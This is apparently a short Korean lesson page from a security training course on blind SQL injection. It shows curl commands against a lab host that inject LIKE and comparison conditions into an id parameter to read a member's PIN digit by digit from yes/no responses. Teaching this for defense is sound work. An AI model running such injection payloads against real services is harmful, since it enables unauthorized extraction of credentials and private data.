---
id: sql-blind
title: 블라인드 SQL 인젝션
order: 6
minutes: 6
---
조심스러운 서버는 오류도, 찾은 줄도 보여 주지 않습니다. "있다 / 없다"만 말합니다.

```bash
$ curl "hood.lab/exists?id=rookie"
있는 회원입니다.
$ curl "hood.lab/exists?id=nobody"
없는 회원입니다.
```

그래도 입력이 문장에 이어 붙는다면, `AND` 뒤에 **질문을 하나 더** 붙일 수 있습니다. 질문이 참이면 줄이 나오고(있다), 거짓이면 안 나옵니다(없다).

## LIKE

`LIKE`는 모양으로 견줍니다. `%`는 "아무 글자나 몇 개든"입니다. `pin LIKE '1%'`는 "pin이 1로 시작하나?"입니다.

```bash
$ curl -G --data-urlencode "id=rookie' AND pin LIKE '1%" hood.lab/exists
있는 회원입니다.
$ curl -G --data-urlencode "id=rookie' AND pin LIKE '7%" hood.lab/exists
없는 회원입니다.
```

마지막 `'`는 적지 않았습니다. 서버가 뒤에 붙이는 `'`가 닫아 주기 때문입니다.

## 한 자리씩

첫 자리를 알았으면 `'10%`, `'11%`…로 둘째 자리를, 같은 식으로 셋째 자리를 묻습니다. 크기로 물으면 더 빠릅니다.

```bash
$ curl -G --data-urlencode "id=rookie' AND pin < '500" hood.lab/exists
있는 회원입니다.
```

오류 문구를 숨기는 것은 방어가 아닙니다. 응답이 두 가지로 갈리기만 하면 읽힙니다.
